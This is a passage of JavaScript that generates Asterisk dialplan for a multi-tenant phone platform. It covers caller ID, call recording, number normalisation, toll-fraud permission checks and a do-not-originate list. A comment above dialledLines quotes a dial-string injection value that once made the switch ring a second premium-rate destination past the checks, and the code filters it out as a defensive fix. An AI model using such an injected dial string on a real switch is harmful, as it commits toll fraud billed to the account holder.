 *   The *name* is set, and is very nearly decorative on a PSTN call: in North
 *   America the terminating carrier discards it and looks the number up in a
 *   CNAM database instead. It is set because some SIP interconnects do carry
 *   it, and because a call that never reaches the PSTN should still say who it
 *   was from. What actually changes a displayed name is publishing to the
 *   database -- services/cnam-provider.js.
 */
function renderCallerId(tenant) {
  const exts = db
    .prepare('SELECT * FROM extensions WHERE tenant_id = ? ORDER BY number')
    .all(tenant.id);
  const numbers = new Map(presentableNumbers(tenant.id).map((n) => [n.e164, n]));
  const fallback = presentedBy(null, tenant);

  const L = [
    '',
    `[cid-${tenant.id}]  ; outbound caller id -- Gosub(cid-${tenant.id},<exten>,1)`,
    `; account default: ${fallback.e164 || 'none -- the carrier substitutes one'}`,
    '; The name below is not what a US called party sees: their carrier looks',
    '; the *number* up in a CNAM database and shows that. The portal publishes',
    '; those listings; this only matters where the name survives the',
    '; interconnect. P-Asserted-Identity comes from send_pai on the trunk',
    '; endpoint, built from the caller id set here -- not from a header line.',
    '',
  ];

  for (const e of exts) {
    const presented = presentedBy(e, tenant);
    const listing = presented.e164 ? numbers.get(presented.e164) : null;
    // The published listing, not this extension's display name: the far end
    // sees whatever is registered against the *number* being presented, so
    // putting the person's name here would disagree with what callers get.
    const name = listing && listing.cnam_enabled ? listing.cnam_registered || listing.cnam : '';

    L.push(
      `exten => ${e.number},1,NoOp(Caller ID for ${e.number}: ${presented.e164 || 'unset'} (${presented.source}))`,
    );
    if (presented.warning) L.push(` same => n,NoOp(WARNING ${sanitize(presented.warning)})`);
    if (presented.e164) {
      L.push(` same => n,Set(CALLERID(num)=${presented.e164})`);
    } else {
      // Nothing to present, and nothing the account holds to fall back on --
      // presentedBy() already tried that. The carrier is about to refuse this
      // call, so the line says which call and why rather than leaving a bare
      // 403 to be worked backwards from.
      L.push(
        ` same => n,NoOp(WARNING ${e.number} has no number to present and this account holds none)`,
        ' same => n,NoOp(WARNING the carrier will reject this call -- assign the account a number)',
      );
    }
    if (name) L.push(` same => n,Set(CALLERID(name)=${sanitize(name)})`);
    L.push(' same => n,Return()', '');
  }

  // A line added since the last config push gets the account default, which
  // is what every other unconfigured line gets. Presenting nothing here would
  // look like a trunk fault rather than a stale config.
  // So does a caller from outside whom somebody here has passed on to another
  // outside number: the call is the account's, and its own number is the only
  // one the carrier takes it with. Such a caller is +1 and ten digits, and a
  // Gosub that finds no extension hangs the channel up.
  L.push(`exten => ${ANYBODY},1,NoOp(no caller id compiled for \${EXTEN} -- using the account default)`);
  if (fallback.e164) L.push(` same => n,Set(CALLERID(num)=${fallback.e164})`);
  L.push(' same => n,Return()', '');

  return L;
}

/**
 * Whoever may be calling, as the last pattern of rec-<tenant> and cid-<tenant>:
 * a line written since the last push, a number from outside with or without its
 * plus, or the word a carrier sends for a caller who hides theirs. Not a single
 * character, which is what the switch's own extensions are (h, i, t).
 */
const ANYBODY = '_[+0-9A-Za-z].';

const STRAY_CONTEXT = (tenantId) => `stray-${Number(tenantId)}`;
const ownTrunks = (tenantId) => db.prepare("SELECT id FROM trunks WHERE owner_type = 'tenant' AND owner_id = ? ORDER BY id").all(tenantId);

/**
 * In front of every outside pattern: a call the carrier has just brought in is
 * not one to send back out.
 *
 * An account's own trunk delivers into the account's own context, where these
 * patterns are. A number still pointed here by the carrier and not in the
 * portal, taken away or not added yet, matched one of them, and the call went
 * out again on the account's bill. Where the carrier brought that one back as
 * well, one caller took every line the account has.
 *
 * Only a call that has done nothing but arrive. One that came in by a number
 * of the account's has a direction; so has the far end of a call out; and
 * somebody one of the phones passed on, or the far end of a forward, was
 * talking to someone and is up. All of those go on being sent where they were.
 */
const strayFromTrunk = (tenant) =>
  ownTrunks(tenant.id).map(
    (t) =>
      ` same => n,GotoIf($["\${CALL_DIRECTION}" = "" & "\${CHANNEL(endpoint)}" = "${trunkId(t)}" & "\${CHANNEL(state)}" != "Up"]?${STRAY_CONTEXT(tenant.id)},\${EXTEN},1)`,
  );

/** What that caller hears, as [from-pstn] says it, but without answering: nobody pays to be told. */
function renderStray(tenant) {
  if (!ownTrunks(tenant.id).length) return [];
  return [
    `[${STRAY_CONTEXT(tenant.id)}]`,
    "; A call in on the account's own trunk, for a number that is not in the portal.",
    'exten => _[*+0-9].,1,NoOp(Inbound ${EXTEN} on ${CHANNEL(endpoint)} matches no number on this account)',
    ' same => n,Set(__CALL_DIRECTION=inbound)',
    ' same => n,Set(CDR(direction)=inbound)',
    keepDialled('${EXTEN}'),
    ' same => n,Progress()',
    ' same => n,Playback(ss-noservice,noanswer)',
    // 1, "no such number", which is what the carrier has to be told to stop.
    ' same => n,Hangup(1)',
    '',
  ];
}

/** A number or a pattern with *67 in front of it. */
const withHideCode = (dialled) => (dialled.startsWith('_') ? `_${FEATURE_CODES.hide_number}${dialled.slice(1)}` : `${FEATURE_CODES.hide_number}${dialled}`);

/**
 * The lines that keep a call's number from being shown, after the ordinary
 * ones have chosen it.
 *
 * The caller id is marked private, so the switch writes "anonymous" where it
 * goes in From, and leaves out the P-Asserted-Identity it otherwise builds. The
 * carrier has to have the number all the same: it signs the call with it, bills
 * by it, answers for it if the call is traced, and refuses a call without one.
 * So it is said on the carrier's leg, with the request not to pass it on.
 *
 * REC_TOUCH_OPT is the one thing the outbound path takes from whoever comes
 * into it, and whatever the recording put there stays. It is why nothing about
 * this is written in the outbound contexts, where 911 is.
 */
const hideNumber = (tenant) => [
  ' same => n,Set(_HIDDEN_NUMBER=${FILTER(0-9+,${CALLERID(num)})})',
  ' same => n,Set(CALLERID(pres)=prohib)',
  ` same => n,Set(REC_TOUCH_OPT=\${REC_TOUCH_OPT}b(cidhide-${tenant.id}^s^1))`,
];

function renderHiddenNumber(tenant) {
  const host = sanitize(outboundTrunkFor(tenant.id)?.host).replace(/[^A-Za-z0-9.-]/g, '');
  return [
    `[cidhide-${tenant.id}]  ; on the carrier's leg of a call dialled with ${FEATURE_CODES.hide_number}`,
    // The two headers of RFC 3325: who it is, for the carrier, and not to say so.
    ...(host ? [`exten => s,1,Set(PJSIP_HEADER(add,P-Asserted-Identity)=<sip:\${HIDDEN_NUMBER}@${host}>)`] : ['exten => s,1,NoOp(no carrier trunk on this account)']),
    ' same => n,Set(PJSIP_HEADER(add,Privacy)=id)',
    ' same => n,Return()',
    '',
  ];
}

/**
 * Call recording, compiled per extension into its own context.
 *
 * Entered as Gosub(rec-<tenant>,<extension>,1(<direction>)) from wherever a
 * call is about to be bridged. It sets REC_FILE when the call should be
 * recorded and leaves it empty when it should not, so the caller can start
 * MixMonitor without knowing any of the policy.
 *
 * The decision is compiled in rather than evaluated at call time: which
 * directions an extension records is known when the config is generated, and
 * a dialplan branch that reads a policy string would be a second place for
 * the rule to live and drift.
 *
 * The filename must agree exactly with relativePathFor() in
 * services/recording.js -- that is what lets the portal index the file
 * afterwards. If one changes, so does the other.
 */
function renderRecording(tenant) {
  const settings = settingsFor(tenant.id);
  const exts = db
    .prepare('SELECT * FROM extensions WHERE tenant_id = ? ORDER BY number')
    .all(tenant.id);
  const root = storageRoot();

  const L = [
    '',
    `[rec-${tenant.id}]  ; call recording -- Gosub(rec-${tenant.id},<exten>,1(<direction>))`,
    `; account default: ${settings.mode}; announcement: ${settings.announcement ? 'on' : 'off'};` +
      ` beep: ${settings.beep ? 'on' : 'off'}; retention: ${
        settings.retention_days > 0 ? `${settings.retention_days} days` : 'indefinite'
      }`,
    '',
  ];

  let recorded = 0;
  let touchable = 0;
  for (const e of exts) {
    const policy = policyFor(e, settings);
    // Whether this line's holder may start a recording part-way through a
    // call. Independent of the policy above, and it applies precisely where
    // the policy does not -- see onDemandAllowed() for why an explicit 'off'
    // is the one thing that takes it away.
    const touch = onDemandAllowed(e, settings);
    if (touch) touchable++;
    // Comma, not a semicolon. A semicolon inside an application's arguments
    // is a comment marker: Asterisk truncated this line at it, lost the
    // closing parenthesis, and logged "No closing parenthesis found?" once
    // per extension on every dialplan reload.
    L.push(
      `exten => ${e.number},1,NoOp(recording policy for ${e.number}: ${policy},` +
        ` one-touch: ${touch ? touchCode(settings) : 'not available'})`,
    );

    if (policy === 'off') {
      L.push(' same => n,Set(REC_FILE=)', ' same => n,Set(REC_ANNOUNCE=)');
      L.push(...(touch ? touchSetup(tenant, settings, e.number) : touchClear()));
      L.push(' same => n,Return()', '');
      continue;
    }
    recorded++;

    // 'all' records whichever way the call is going, so it needs no test.
    // The named directions get one, and jump to the same clean exit.
    if (policy !== 'all') {
      L.push(` same => n,GotoIf($["\${ARG1}" != "${policy}"]?skip)`);
    }

    // Built the same way relativePathFor() builds it: YYYY/MM/tenant-N/
    // <timestamp>_<extension>_<direction>_<last 12 of uniqueid>.wav
    const dir = `${root}/\${STRFTIME(\${EPOCH},UTC,%Y/%m)}/tenant-${tenant.id}`;
    const name =
      `\${STRFTIME(\${EPOCH},UTC,%Y-%m-%dT%H-%M-%S)}_${e.number}_\${ARG1}_` +
      `${CALL_TAIL}.wav`;

    L.push(
      ` same => n,Set(REC_REL=\${STRFTIME(\${EPOCH},UTC,%Y/%m)}/tenant-${tenant.id}/${name})`,
      // MixMonitor will not create the directory, and a month rolls over at
      // midnight with nobody watching.
      ...ensureDir(dir),
      ` same => n,Set(REC_FILE=${root}/\${REC_REL})`,
      // Carried on the CDR so the portal can index the file when the call
      // ends, without having to guess the name back.
      ' same => n,Set(CDR(userfield)=rec:${REC_REL})',
    );

    if (settings.announcement) {
      const sound = soundOf(tenant, settings.announcement_sound, 'beep');
      // Two parties, two ways of telling them. The one already on this
      // channel hears it now; the one being called hears it on answer, via
      // the A() option that whoever dials picks up from REC_ANNOUNCE.
      L.push(` same => n,Playback(${sound})`, ` same => n,Set(REC_ANNOUNCE=${sound})`);
    }

    // This call is already being recorded, so one-touch is not offered on it.
    //
    // Not an oversight and not tidiness: automixmon toggles, and StopMixMonitor
    // stops every MixMonitor on the channel. Handing the key to somebody on a
    // call the account has decided to record would let them switch that
    // recording off, which is exactly what the policy exists to prevent.
    L.push(...touchClear());
    L.push(' same => n,Return()');
    if (policy !== 'all') {
      // The skip path clears both: a call this policy does not cover must not
      // be recorded *and* must not be announced as though it were. It is also
      // where one-touch belongs -- an inbound-only line placing an outbound
      // call is not being recorded, so the key is available on it.
      L.push(' same => n(skip),Set(REC_FILE=)', ' same => n,Set(REC_ANNOUNCE=)');
      L.push(...(touch ? touchSetup(tenant, settings, e.number) : touchClear()));
      L.push(' same => n,Return()');
    }
    L.push('');
  }

  // An extension not in the table -- added since the last config push --
  // must not silently start recording, and must not fail the call either.
  L.push(
    `exten => ${ANYBODY},1,NoOp(no recording policy for \${EXTEN})`,
    ' same => n,Set(REC_FILE=)',
    ' same => n,Set(REC_ANNOUNCE=)',
    ...touchClear(),
    ' same => n,Return()',
    '',
  );

  if (!recorded) {
    L.push('; No extension on this account records calls automatically.', '');
  }
  if (!touchable) {
    L.push('; No extension on this account can start a recording mid-call.', '');
  }
  return L;
}

/**
 * The channel variables that make one-touch recording work on this call.
 *
 * Asterisk's automixmon feature starts a MixMonitor when the party holding it
 * dials the feature code. Left to itself it invents a filename in the monitor
 * spool, which the portal would never find -- so TOUCH_MIXMONITOR names the
 * file in our own tree, and the path goes onto the CDR user field the same way
 * an automatic recording's does. The indexer treats that entry as a maybe: the
 * name is written now, the file only appears if somebody presses the key.
 *
 * The suffix keeps it distinct from the automatic recording of the same call.
 * Both can exist -- an inbound-only account whose agent records an outbound
 * call has two files from two separate decisions.
 *
 * MESSAGE_START and MESSAGE_STOP are not optional and not tied to the
 * announcement setting. That setting covers a notice at call setup, which
 * cannot possibly cover a recording that begins ten minutes in.
 */
function touchSetup(tenant, settings, lineNumber, { direction = '${ARG1}', option = null } = {}) {
  const root = storageRoot();
  const dir = `${root}/\${STRFTIME(\${EPOCH},UTC,%Y/%m)}/tenant-${tenant.id}`;
  const sounds = touchSounds(settings);
  // No extension on the end: TOUCH_MIXMONITOR is the base name, and Asterisk
  // appends TOUCH_MIXMONITOR_FORMAT to it.
  const base =
    `\${STRFTIME(\${EPOCH},UTC,%Y-%m-%dT%H-%M-%S)}_${lineNumber}_${direction}_` +
    `${CALL_TAIL}-otr`;

  return [
    ` same => n,Set(OTR_REL=\${STRFTIME(\${EPOCH},UTC,%Y/%m)}/tenant-${tenant.id}/${base})`,
    // MixMonitor will not create the directory, and a month rolls over at
    // midnight with nobody watching.
    ...ensureDir(dir),
    ` same => n,Set(TOUCH_MIXMONITOR=${root}/\${OTR_REL})`,
    ' same => n,Set(TOUCH_MIXMONITOR_FORMAT=wav)',
    ` same => n,Set(TOUCH_MIXMONITOR_MESSAGE_START=${sounds.start})`,
    ` same => n,Set(TOUCH_MIXMONITOR_MESSAGE_STOP=${sounds.stop})`,
    // Per-channel override of the featuremap code (Asterisk 12 and later).
    // features.conf carries the platform-wide default; this is what lets one
    // account use a different code because *3 is already taken on its phones.
    // A switch that does not honour it simply uses the global code.
    ` same => n,Set(AUTOMIXMON=${touchCode(settings)})`,
    ' same => n,Set(CDR(userfield)=otr:${OTR_REL}.wav)',
    // Which Dial() option offers the key, and to whom. `x` is the *called*
    // party, `X` the *calling* one -- and the party we mean is whichever one
    // is ours. On an inbound call that is the person answering; on an internal
    // or outbound call it is the person who dialled, which is the same line
    // this gosub was entered for. The outside caller is never given it.
    ` same => n,Set(REC_TOUCH_OPT=${option ?? '${IF($["${ARG1}"="inbound"]?x:X)}'})`,
  ];
}

/** No one-touch on this call -- and say so in every variable that decides it. */
const touchClear = () => [
  ' same => n,Set(REC_TOUCH_OPT=)',
  ' same => n,Set(TOUCH_MIXMONITOR=)',
];

/**
 * The MixMonitor call itself, emitted wherever a recorded call is bridged.
 *
 * `b` keeps only the bridged audio, so ringing and hold music are not stored
 * -- less to keep, and less of it is somebody's private hold time.
 */
function startRecording(settings) {
  const options = ['b'];
  // Periodic beep while recording, which several states accept as notice on
  // its own and which some call centres run alongside a spoken one.
  // MixMonitor's B(interval) option; Asterisk 13 and later.
  if (settings.beep) options.push(`B(${Number(process.env.RECORDING_BEEP_SECONDS || 15)})`);
  return [
    ' same => n,ExecIf($["${REC_FILE}" != ""]?' + `MixMonitor(\${REC_FILE},${options.join('')}))`,
  ];
}

/**
 * A dialled number in the shape the carrier expects.
 *
 * Telnyx -- and every carrier the portal provisions -- wants +E.164 on an
 * outbound INVITE. A ten-digit number sent as ten digits is refused with a
 * 404, which reads on this end as "that number does not exist" and sends
 * somebody looking at the number rather than at its format.
 *
 * Used at render time for numbers already in the database (a call forward, an
 * extension that rings an outside line). Digits somebody dials on a handset
 * are normalised in the dialplan instead, by normaliseLines() below -- they
 * are not known until the call is placed.
 *
 * OUTBOUND_DIAL_FORMAT=raw turns all of this off, for a carrier that wants
 * national format. Nothing is guessed in that mode: what was dialled is sent.
 */
export function toE164(value, country = '1') {
  const raw = String(value ?? '').trim();
  if (!raw) return '';
  if (dialFormat() === 'raw') return raw.replace(/[^\d+*#]/g, '');
  if (raw.startsWith('+')) return `+${raw.slice(1).replace(/\D/g, '')}`;

  const digits = raw.replace(/\D/g, '');
  // An international prefix somebody typed as they would dial it.
  if (digits.startsWith('011')) return `+${digits.slice(3)}`;
  if (digits.length === 11 && digits.startsWith(country)) return `+${digits}`;
  if (digits.length === 10) return `+${country}${digits}`;
  // Anything else -- a short code, a feature code, an extension, something
  // unusual -- is passed through rather than mangled into a number that would
  // reach somebody else. Not `digits`: that strips the star off *97, which is
  // a different thing entirely from 97.
  return raw.replace(/[^\d+*#]/g, '');
}

const dialFormat = () => (process.env.OUTBOUND_DIAL_FORMAT || 'e164').trim().toLowerCase();

/**
 * Both shapes a dialled number arrives in.
 *
 * `_X.` matches digits and does *not* match a number beginning with a plus --
 * X is 0-9 only. The tenant contexts offer `_+.` as one of their outbound
 * patterns, so a handset configured to dial E.164 sends one, and a context
 * that only carried `_X.` would drop exactly those calls with no matching
 * extension. Both patterns, everywhere, running the same body.
 */
const DIALLED_PATTERNS = ['_X.', '_+X.'];

/**
 * Normalising in dialplan, for digits only known at call time.
 *
 * Ordered so no branch can catch a number meant for the one below it: the
 * international prefix is longest and is tested first, and each step jumps
 * straight to the dial once the number carries a plus. Written out rather than
 * folded into one expression because this is what somebody reads at 2am with a
 * customer on the phone.
 *
 * Operates on DIALNUM rather than EXTEN because the two entry patterns above
 * set it and then share this body -- EXTEN would be whichever label got here.
 *
 * `label` is where a number that is finished goes next, and it must be the
 * first permission check when there is one, never the Dial. It used to be the
 * Dial, always: every number that had, or was given, a plus -- which is every
 * ordinary ten-digit number, and every international one -- jumped straight
 * past the checks, so an account with international calling off could ring
 * Jamaica and London. See whereLines, which is the only caller.
 */
function normaliseLines(label, name = 'DIALNUM') {
  const v = `\${${name}}`;
  const first = (n) => `\${${name}:0:${n}}`;
  return [
    ` same => n,GotoIf($["${first(1)}" = "+"]?${label})`,
    ` same => n,ExecIf($["${first(3)}" = "011"]?Set(${name}=+\${${name}:3}))`,
    ` same => n,GotoIf($["${first(1)}" = "+"]?${label})`,
    ` same => n,ExecIf($[\${LEN(${v})} = 11 & "${first(1)}" = "1"]?Set(${name}=+${v}))`,
    ` same => n,GotoIf($["${first(1)}" = "+"]?${label})`,
    ` same => n,ExecIf($[\${LEN(${v})} = 10]?Set(${name}=+1${v}))`,
  ];
}

/**
 * The permission gate, as dialplan lines.
 *
 * Runs after normalisation and before the Dial. Nothing is emitted for a
 * permission that is granted, so an account allowed everywhere carries no
 * check at all -- a gate that is always open should not cost a call two
 * evaluations on every dial.
 *
 * REGEX() is POSIX extended and has no negative lookahead, so the allowed NANP
 * set is matched positively and the *absence* of a match is what routes to
 * `intl`. That keeps the list an allow-list: an area code assigned next year
 * is refused until somebody prices it, rather than admitted as domestic the
 * day it exists.
 *
 * Compared with 0 or 1 rather than negated: `$[!${REGEX(...)}]` is one more
 * piece of syntax that has to be right for the refusal to happen at all.
 */
function permissionLines(tenant, name = 'DIALNUM') {
  const out = [];
  const number = `\${${name}}`;
  // Stopped for the day's total: every number but a toll-free one. First,
  // because raw mode sends a short number straight past the rest.
  if (spendBlocked(tenant)) {
    out.push(` same => n,GotoIf($[\${REGEX("${tollFreeRegex()}" ${number})} = 0]?spend,1)`);
  }
  if (!premiumAllowed(tenant)) {
    out.push(` same => n,GotoIf($[\${REGEX("${premiumRegex()}" ${number})} = 1]?premium,1)`);
  }
  if (!internationalAllowed(tenant)) {
    // In raw mode a short number is sent as it is and always was: seven
    // digits, or a short code, to a carrier that takes national format. It
    // cannot be abroad, and there is nothing to compare it with.
    if (dialFormat() === 'raw') out.push(` same => n,GotoIf($[\${REGEX("^[0-9]{1,7}$" ${number})} = 1]?dial)`);
    // Anything that is not +1 at all: 011 dialling and +<country>.
    out.push(` same => n,GotoIf($["\${${name}:0:2}" != "+1"]?intl,1)`);
    // And +1 into a NANP country that is not priced.
    out.push(` same => n,GotoIf($[\${REGEX("${nanpAllowedRegex()}" ${number})} = 0]?intl,1)`);
  }
  return out;
}

/**
 * From the digits dialled to the Dial: put them in +E.164, then check where
 * the account may call. One function, so that the jumps in the first half
 * cannot land anywhere but the start of the second.
 *
 * With OUTBOUND_DIAL_FORMAT=raw the carrier is sent exactly what was dialled.
 * That used to mean no checks at all, because there was no normalised number
 * to check. Now one is worked out on a variable of its own, WHERENUM, which
 * is looked at and never dialled.
 */
function whereLines(tenant) {
  const raw = dialFormat() === 'raw';
  const name = raw ? 'WHERENUM' : 'DIALNUM';
  const checks = permissionLines(tenant, name);
  if (raw && !checks.length) return [];
  const label = checks.length ? 'where' : 'dial';
  if (checks.length) checks[0] = checks[0].replace(' same => n,', ` same => n(${label}),`);
  return [
    ...(raw ? [` same => n,Set(WHERENUM=\${FILTER(0-9+,${NUMBER_PART})})`] : []),
    ...normaliseLines(label, name),
    ...checks,
  ];
}

/** What was dialled, up to any `;name=value` a program put after it. */
const NUMBER_PART = '${CUT(EXTEN,\\;,1)}';

/**
 * The first line of an ordinary outbound call: what will be dialled.
 *
 * Only the characters a phone number has. `_+X.` matches a plus, a digit and
 * then anything at all, and a SIP program can put anything at all after them:
 * `+442071234567&PJSIP/19005551212@trunk-1` made this account's Dial ring a
 * second destination of the caller's choosing, by any trunk on the switch and
 * past every check below. A real number comes through unchanged.
 *
 * Only what is before a semicolon, too. A tel: link and some softphones put
 * parameters there -- `+12125550123;ext=123` -- and once the punctuation was
 * gone the 123 was three more digits of the number.
 *
 * In raw mode, where what was dialled is sent as it is, a number carrying one
 * of the characters Dial() acts on is refused instead.
 */
const dialledLines = (pattern) =>
  dialFormat() === 'raw'
    ? [
        `exten => ${pattern},1,Set(DIALNUM=\${EXTEN})`,
        ' same => n,GotoIf($[${REGEX("[@&/,|]" ${EXTEN})} = 1]?malformed,1)',
      ]
    : [`exten => ${pattern},1,Set(DIALNUM=\${FILTER(0-9+*#,${NUMBER_PART})})`];

/**
 * A refusal: said to the caller, written down, and never an answer.
 *
 * Early media rather than an answer, as on an account whose calling is
 * restricted. Playback() on its own answers the call first, and a refused
 * call that counts as answered is one the account is billed for and one that
 * adds minutes to the very limit that blocked it.
 *
 * The recording is in the core sound set, which every Asterisk has. The event
 * is what puts the refusal in the activity log (services/dial-refusals.js):
 * somebody who cannot ring a number asks why, and the answer has to be
 * somewhere other than the switch's own log.
 */
const refusalLines = (tenant, reason, said, prompt = REFUSED_PROMPT) => [
  `exten => ${reason},1,NoOp(${said})`,
  keepDialled('${DIALNUM}'),
  ...refusedRecord(tenant, reason, said),
  ...refusedSaid(prompt),
  '',
];

/**
 * Only what a number or the name of a phone is made of, so that nothing in it
 * can start a header or a line of its own.
 */
const refusedArg = (variable) => keep('dialled', `\${${variable}}`);

/**
 * The number, kept for the call history. A refusal is an extension with a name,
 * and the switch's record of the call has that name where the number belongs:
 * somebody looking for the call they could not make found "intl". The field is
 * the one that already carries the number an outside caller rang, and on such a
 * call it is left as it is. See REFUSED_AT.
 */
const keepDialled = (value) => ` same => n,ExecIf($["\${CDR(did)}" = ""]?Set(CDR(did)=${keep('dialled', value)}))`;

/** Where a refused call ends in the dialplan: names, never something anybody dialled. */
const REFUSED_AT = new Set(['intl', 'premium', 'spend', 'malformed', 'ceiling', 'dno', 'refused', 'emergency_only']);

function refusedRecord(tenant, reason, said) {
  return [
    ` same => n,Verbose(0,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) tried ${refusedArg('DIALNUM')} - refused: ${said})`,
    ` same => n,UserEvent(DialRefused,Tenant: ${tenant.id},Reason: ${reason},` +
      `Dialled: ${refusedArg('DIALNUM')},CallerID: ${refusedArg('CALLERID(num)')},Endpoint: ${refusedArg('CHANNEL(endpoint)')})`,
  ];
}

function refusedSaid(prompt = REFUSED_PROMPT) {
  return [
    ' same => n,Progress()',
    ` same => n,Playback(${prompt},noanswer)`,
    // 21, "call rejected": a deliberate refusal by policy, which is exactly
    // what this is. Not 34 (congestion), which says try again later and
    // invites a retry loop against a number that will never be allowed.
    ' same => n,Hangup(21)',
  ];
}

/** "Your call cannot be completed as dialed." In Asterisk's core sounds. */
export const REFUSED_PROMPT = 'cannot-complete-as-dialed';

/**
 * 911, 933, 988 and 711, and the same with the +, or the +1, that a phone set
 * to dial E.164 puts in front of whatever it is given. These have entries of
 * their own in an account's outbound context, straight to the carrier, so
 * nothing below can stand in their way whatever brought them here.
 */
const NEVER_CHECKED = ['911', '933', ...ALWAYS_CONNECTED.map((s) => s.number)];
const withPlus = (numbers) => numbers.flatMap((n) => [n, `+${n}`, `+1${n}`]);

/** The trunk an account's outbound calls leave by, or null. */
export function outboundTrunkFor(tenantId) {
  return (
    db
      .prepare(
        `SELECT * FROM trunks WHERE owner_type='tenant' AND owner_id=? AND status != 'disabled'
          ORDER BY id LIMIT 1`,
      )
      .get(tenantId) ?? null
  );
}

/**
 * Where one account's outbound calls go.
 *
 * One context per account, and that is the whole reason this is generated at
 * all. The hand-written version it replaces named a single endpoint --
 * `trunk-primary` -- for the entire platform. That was right when a trunk was
 * a platform-wide thing and wrong the moment every customer got their own: one
 * account's calls would leave by another account's carrier connection, billed
 * to them and presenting their caller id.
 *
 * An account with no trunk is refused here, with a cause the switch logs,
 * rather than dialled into an endpoint that does not exist -- which Asterisk
 * reports as a chan_pjsip warning several layers away from anything naming the
 * account.
 */
/**
 * The do-not-originate list, as a context of exact numbers.
 *
 * No call may leave presenting one of these as its caller ID: numbers that
 * only ever receive calls, numbers nobody has been assigned, numbers a
 * traceback found being spoofed. The list is kept by platform staff
 * (services/trust.js). Each number is written in the three forms a caller ID
 * can take -- +1 and ten digits, 1 and ten digits, ten digits -- so the match
 * does not depend on how the line was set up.
 *
 * Exact extensions and no pattern, so DIALPLAN_EXISTS() answers "is this
 * number listed" and nothing else. Nothing is rendered while the list is
 * empty, which keeps every installed configuration as it was until somebody
 * adds a number.
 */
function renderDnoList() {
  // Never more than the cap the portal enforces on adding (DNO_LIMIT in
  // services/trust.js): reloading a dialplan of exact extensions slows
  // sharply past a few thousand, and a reload that outlasts the sync's
  // timeout is reported as a failed one.
  const numbers = dnoNumbers().slice(0, DNO_LIMIT);
  if (!numbers.length) return [];
  const L = [
    '[dno-list]  ; do-not-originate: caller ids no call may leave with',
  ];
  for (const e164 of numbers) {
    const digits = String(e164).replace(/\D/g, '');
    if (!digits) continue;
    const forms = e164.startsWith('+1') && digits.length === 11
      ? [`+${digits}`, digits, digits.slice(1)]
      : [`+${digits}`, digits];
    for (const form of forms) L.push(`exten => ${form},1,NoOp(on the do-not-originate list)`);
  }
  L.push('');
  return L;
}

/**
 * The check on the way out: the caller ID is set by now (cid-<tenant>, or the
 * menu transfer that set it before jumping here), so this is the number the
 * carrier would receive. Emergency calls never come through this context.
 */
function dnoLines(active) {
  if (!active) return [];
  return [' same => n,GotoIf(${DIALPLAN_EXISTS(dno-list,${CALLERID(num)},1)}?dno,1)'];
}

function dnoRefusal(tenant) {
  return [
    `exten => dno,1,NoOp(Caller ID \${CALLERID(num)} is on the do-not-originate list)`,
    keepDialled('${DIALNUM}'),
    ` same => n,Verbose(0,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) tried to present ` +
      'do-not-originate number ${CALLERID(num)} dialling ${DIALNUM} - refused)',
    // 21, call rejected: a refusal by policy, not a fault worth retrying.
    ' same => n,Playback(ss-noservice)',
    ' same => n,Hangup(21)',
    '',
  ];
}

function renderOutboundForTenant(tenant) {
  const trunk = outboundTrunkFor(tenant.id);
  const L = [`[outbound-tenant-${tenant.id}]  ; ${sanitize(tenant.name)}`];

  if (!trunk) {
    for (const pattern of DIALLED_PATTERNS) {
      L.push(
        `exten => ${pattern},1,NoOp(No carrier trunk on this account -- outbound refused)`,
        ` same => n,Verbose(1,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) has no trunk -- outbound \${EXTEN} refused)`,
        // 38 is "network out of order": a fault at this end, which is what
        // this is, rather than a busy or an invalid number worth redialling.
        ' same => n,Hangup(38)',
      );
    }
    L.push('');
    return L;
  }

  const id = trunkId(trunk);
  // A ceiling on simultaneous outbound calls for this account.
  //
  // GROUP() puts the channel in a counted set and GROUP_COUNT() reads how
  // many are in it, including this one -- so `> ceiling` admits exactly
  // `ceiling` calls and refuses the next.
  //
  // This is a fraud ceiling, not a capacity limit: it is set well above what
  // the account can plausibly use, because outbound concurrency costs nothing
  // to reserve and a limit that bites in normal use is a busy signal. See
  // lib/outbound-ceiling.js for how the number is arrived at.
  //
  // The group is set *before* the count is read and after nothing else, so
  // two calls arriving together cannot both see the pre-increment figure.
  const cap = outboundCeiling(tenant);
  const dno = dnoNumbers().length > 0;
  const dialled = (pattern) => {
    // 911, 933, 988 and 711 given entries of their own (below): straight to
    // the carrier. They used to run the whole body, and its permission gate
    // sends anything not starting +1 to `intl` -- so with international off,
    // the default, "911" arriving here was refused. Nothing may stand between
    // these and the carrier: not the gate, not the ceiling.
    if (!DIALLED_PATTERNS.includes(pattern)) {
      L.push(
        `exten => ${pattern},1,Set(DIALNUM=\${EXTEN})`,
        ` same => n,NoOp(Outbound \${DIALNUM} for ${sanitize(tenant.name)} via ${id})`,
        ` same => n,Dial(PJSIP/\${DIALNUM}@${id},60,\${DIALOPTS})`,
        ' same => n,NoOp(Outbound ended: ${DIALSTATUS})',
        ' same => n,Hangup()',
      );
      return;
    }
    L.push(
      ...dialledLines(pattern),
      ` same => n,NoOp(Outbound \${DIALNUM} for ${sanitize(tenant.name)} via ${id})`,
      // Only on the ordinary patterns. A restricted account routes 911, 933,
      // 988 and 711 through this same body, and nothing may stand between an
      // emergency call and the carrier.
      ...dnoLines(dno && DIALLED_PATTERNS.includes(pattern)),
      ` same => n,Set(GROUP(outbound)=tenant-${tenant.id})`,
      ` same => n,GotoIf($[\${GROUP_COUNT(tenant-${tenant.id}@outbound)} > ${cap.ceiling}]?ceiling,1)`,
      // Where this account may dial, checked on the *normalised* number.
      //
      // After normaliseLines, it is +E.164 whatever was keyed -- ten
      // digits, eleven, 011, or a + -- so one check covers every way of
      // dialling the same place. Checking the keyed digits instead would mean
      // four rules and a gap between them.
      //
      // The NANP test is an allow-list inverted, not a block-list. A call to
      // Jamaica is `1 876 ...`: eleven digits, no 011, and identical at the
      // keypad to a call to Denver. Blocking 011 alone leaves the door that
      // toll fraud actually uses.
      ...whereLines(tenant),
      // DIALOPTS carries the recording announcement and the one-touch option
      // out of the tenant context. A call that skips it is a call the account
      // believes is being recorded and is not.
      ` same => n(dial),Dial(PJSIP/\${DIALNUM}@${id},60,\${DIALOPTS})`,
      ' same => n,NoOp(Outbound ended: ${DIALSTATUS})',
      ' same => n,Hangup()',
    );
  };

  // Calling restricted for non-payment (services/collections.js). The tenant
  // context already refuses the numbers a handset dials, but that is not the
  // only way into this context: an extension pointed at an outside number,
  // and a menu, group or fallback sent to one, arrive here by Goto without
